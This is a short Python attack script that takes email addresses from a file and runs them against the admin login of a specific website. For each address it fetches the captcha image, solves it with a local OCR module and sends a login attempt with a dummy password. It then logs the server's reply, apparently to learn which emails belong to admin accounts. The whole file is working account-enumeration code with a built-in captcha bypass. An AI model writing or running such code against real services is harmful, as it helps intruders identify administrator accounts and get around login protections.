import sys,os,requests,random,string,time
sys.path.insert(0,os.path.dirname(os.path.abspath(__file__)))
import ocr3
i=int(sys.argv[1]); n=int(sys.argv[2])
ems=[l.strip() for l in open(os.path.join(os.path.dirname(os.path.abspath(__file__)),"emails200.txt")) if l.strip()]
chunk=ems[i::n]
BASE="https://zhiliuai.org"; UA="Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
def sid(): return ''.join(random.choice(string.ascii_lowercase+string.digits) for _ in range(26))
for em in chunk:
    for _ in range(2):
        s=sid(); h={"cookie":f"ACG-SHOP={s}","referer":BASE+"/admin/authentication/login","user-agent":UA}
        try:
            r=requests.get(BASE+"/user/captcha/image?action=adminLogin",headers=h,timeout=20)
            if r.content[:8]!=b'\x89PNG\r\n\x1a\n': continue
            open("c.png","wb").write(r.content); code,_=ocr3.read("c.png")
            h2=dict(h); h2["origin"]=BASE
            r2=requests.post(BASE+"/admin/api/authentication/login",data={"email":em,"password":"x","captcha":code},headers=h2,timeout=20)
            msg=r2.json().get("msg","")
            if "验证码" in msg: continue
            print(f"EM\t{em}\t{msg}",flush=True); break
        except Exception: time.sleep(0.3)
